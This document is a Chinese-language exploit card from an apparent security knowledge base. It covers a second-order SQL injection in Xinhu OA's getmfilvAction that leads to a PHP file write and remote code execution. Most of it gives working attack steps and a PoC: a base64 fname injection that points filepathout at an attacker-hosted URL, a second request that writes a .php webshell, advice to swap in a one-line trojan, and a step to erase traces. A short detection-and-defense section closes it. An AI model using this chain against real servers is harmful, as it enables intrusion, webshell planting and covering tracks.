---
id: web-php-rce-xinhu-getmfilv-file-record-createtxt-php
title: 信呼OA getmfilvAction 二阶文件写入 RCE：fname 注入改写 file 记录 filepathout/fileext，二次请求让 createtxt 把远程内容写成 .php
type: scenario
domain: web
path: web/php/rce
technique: xinhu-getmfilv-inserted-file-record-createtxt-php-write
tags:
- php
- xinhu
- oa
- rce
- sqli
- second-order
- file-write
- createtxt
- filepathout
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1046
  verified_at: '2026-12-10T16:50:00+08:00'
  notes: 已对照原文与图06-09核对：getmfilvAction取filepathout/filepath做file_get_contents并由fileext拼后缀、fname经base64decode拼接insert可追加filepath/fileext=php/filepathout列、第二次请求写upload/2025-03/17_rocktpl4198_529.php并访问得到PHP7.3.4 phpinfo，均与截图一致；首次响应为内存数组值fileext仍png的细节也已注明；无Cookie与内网地址泄漏；未复跑
url: /docs/web/php/rce/web-php-rce-xinhu-getmfilv-file-record-createtxt-php/
draft: false
kb_aliases:
- 信呼OA getmfilv RCE
- createtxt 写 php
- filepathout 记录投毒
- xinhu_file 表注入投毒
- 二阶任意文件写入
- getmfilv 组合拳后台 RCE
---

## 一句话结论

信呼OA `uploadAction::getmfilvAction()` 会用 `xinhu_file` 表记录的 `filepathout`（或 `filepath`）作为 `file_get_contents` 的源、用记录的 `fileext` 拼出输出文件后缀，再 `rock->createtxt($filepath, $content)` 落盘；先用同一接口的 `fname` insert 注入（base64 解码后进入 `filename` 拼接）追加 `SET filepath='http://attacker/x.txt', fileext='php', filepathout='http://attacker/x.txt'` 投毒一条文件记录，第二次用该记录 id 请求 getmfilv，就会把攻击者 URL 的内容写到 `UPLOAD/<date>/<日>_rocktpl<随机>_<id>.php`，访问该文件即执行任意 PHP（原文写入 phpinfo 页面验证）。

## 原理

- **getmfilvAction 的读写逻辑**：`fileid=(int)` 取记录；`$lujing = $frs['filepathout']`（空则用 `filepath`，支持 `http` 前缀或本地路径）；`$fname = base64decode(fname)`（空则用记录 filename）；输出路径 `UPLOAD/date('Y-m')/date('d')_rocktpl<rand>_<fileid>.<fileext>`；`$this->rock->createtxt($filepath, file_get_contents($lujing))`；随后把 filename/fileext/filepath 等插入新的 file 记录。
- **createtxt 是任意文件写入原语**：`createdir` + `fopen($path,'w')` + `fwrite`，目标路径由服务端生成但后缀 `$fileext` 来自数据库记录；把 `fileext` 写成 `php` 即得到可执行的 Web 文件。
- **file_get_contents 支持远程 URL**：`filepathout` 字段若可控即可拉取攻击者 HTTP 服务的内容；即使目标不出网，也可把 `filepath` 指向目标本地攻击者可写的文件（如上传的其他内容）。
- **记录投毒（第一步）**：同一接口 `fname` 参数先 base64decode 再拼成 insert 的 `filename` 值；构造 `1',filepath='http://attacker/x.txt',fileext='php',filepathout='http://attacker/x.txt'#`（base64 后提交），第一个引号闭合 `filename`，追加恶意 SET 列，`#` 注释掉后续原字段。首次请求的响应数组是内存值（fileext 可能显示原值），以数据库行和后续请求返回为准；注入成功后新记录的 id 即响应中的 `id`。
- **二次调用（第二步）**：用该 id 调用 getmfilv，服务端读取被投毒记录的 filepathout → 远程拉取 payload → 写到以 `.$fileext`（php）结尾的 `UPLOAD/..._<id>.php`；返回的 `data.filepath` 就是 webshell 路径。
- **为什么成立**：文件记录字段（远程源、后缀、路径）本是数据，却被写文件接口当作控制参数信任；注入把「数据」变成「本地可执行文件」，形成二阶 SQL 注入 → 任意文件写入 → RCE。接口自身每次调用都会写文件并插入记录，两个步骤可解耦（先批量投毒、再逐个触发）。
- **前置会话**：原文两次 getmfilv 请求均携带管理员 Cookie（该接口在后台），前台 SQLi/凭据泄露是取得会话的手段（见关联卡）。

## 触发条件

- 目标为存在 `getmfilvAction()` 与 `createtxt()` 的信呼OA 版本，`api.php/index.php?m=upload|api&d=task&a=getmfilv` 路由可达。
- 攻击者能向 `xinhu_file` 表写入/修改一条记录（本链用同一接口的 `fname` insert 注入；也可借助其它数据库写漏洞），并控制 `filepathout`/`filepath`/`fileext`（以及 `filename` 不影响利用）。
- 具有有效后台会话（原文为管理员 Cookie）；目标可出网访问攻击者 HTTP 服务（或 `filepath` 指向目标可读文件）；`UPLOAD` 目录可写且 Web 可访问、允许解析 PHP。
- 仅限授权测试。

## 利用步骤

1. 在攻击机启动 HTTP 服务，托管 payload（如 `<?php phpinfo();?>` 或一句话木马）。
2. 用 `fname` 注入投毒 file 记录：明文 `1',filepath='http://attacker/x.txt',fileext='php',filepathout='http://attacker/x.txt'#`，Base64 后作为 `fname`，请求 `a=getmfilv&m=upload|api&d=task&fileid=<任一有效 id>`；从响应 `id` 记下新记录 id（首次响应字段可能是内存数组值，以二次请求为准）。
3. 用同一会话再次请求 `a=getmfilv&fileid=<新记录 id>`；服务端 `file_get_contents(filepathout)` 拉取远程 payload 并写出 `UPLOAD/<年月>/<日>_rocktpl<随机>_<id>.php`，响应 `data.filepath` 给出路径与大小。
4. 访问该 `.php` 路径验证执行（原文为 PHP 7.3.4 phpinfo 页面）；替换 payload 为一句话木马即可 getshell。
5. 清理生成的 php 文件与 file 表记录，避免留痕。

## PoC

```text
第一步（投毒，fname 需 Base64 编码后提交）：
GET /index.php?a=getmfilv&m=upload|api&d=task&fileid=1&fname=<base64(如下明文)>
Cookie: <管理员会话>
fname 明文：1',filepath='http://attacker/x.txt',fileext='php',filepathout='http://attacker/x.txt'#
→ 响应给出新记录 id（原文为 529）

第二步（触发写文件）：
GET /index.php?a=getmfilv&m=upload|api&d=task&fileid=529
→ 响应 data: fileext=php, filepath=upload/2025-03/17_rocktpl4198_529.php

第三步：访问该 filepath，执行远程 payload（原文为 phpinfo 页面）。
```

（原文 payload 的远程地址为内网测试服务；Base64 需按实际明文自行编码，未在本机复跑。）

## 变体与关联

- 同一注入点（fname base64 → insert filename）的 SQLi 原理与盲注细节：[[web-generic-sqli-xinhu-getmfilv-fname-base64-insert]]；本卡是其「追加 SET 列投毒文件记录 + 二次调用写文件」的二阶利用，注入原子相同但目标、危害与 PoC 不同（SQLi 本身 → 任意 PHP 落盘 RCE）。
- 前台入口（未授权上传文件名注入，可用于拿后台凭据）：[[web-generic-sqli-xinhu-uploaw-upload-filename-unauth-insert]]。
- 同系统其它文件写 RCE：[[web-generic-file-upload-xinhu-savetopdf-fixed-name-abc-png-chain]]、[[web-php-rce-xinhu-flowaction-inputaction-generated-mode-file-comment-breakout]]、[[web-generic-file-upload-xinhu-openkqj-headpic-controlled-filename-write]]。
- 变体：`fname` 的 base64 也可用其它编码/过滤绕过方式；输出后缀可换成 `phtml`/`php5` 等目标可解析后缀；不出网时改用本地路径写入。
- 边界：fname 注入不可用或 file 表字段不可控、`allow_url_fopen` 关闭且无本地文件、`UPLOAD` 不可写/不解析 PHP、后台会话缺失时链不成立；原文未标注版本。

## 检测与防御

- 检测：`getmfilv` 请求的 `fname` 为 Base64 且解码后含 `'`/`filepath=`/`fileext=`/`filepathout=`；`xinhu_file` 表出现 `filepathout` 为外部 URL、`fileext` 为 php 等可执行后缀的记录；应用向外拉取 HTTP 文件后紧接着在 `UPLOAD` 目录生成 `.php`；访问新生成 php 的请求。
- 防御：`record()/toaddval()` 改参数化，fname 做字符白名单；`fileext` 服务端白名单（禁止 php/phtml 等可执行后缀）；`filepathout` 仅允许白名单主机或禁止 http，`filepath` 限定目录；`createtxt` 输出目录禁止 PHP 解析（Web 服务器层）；后台接口强制鉴权并最小权限。
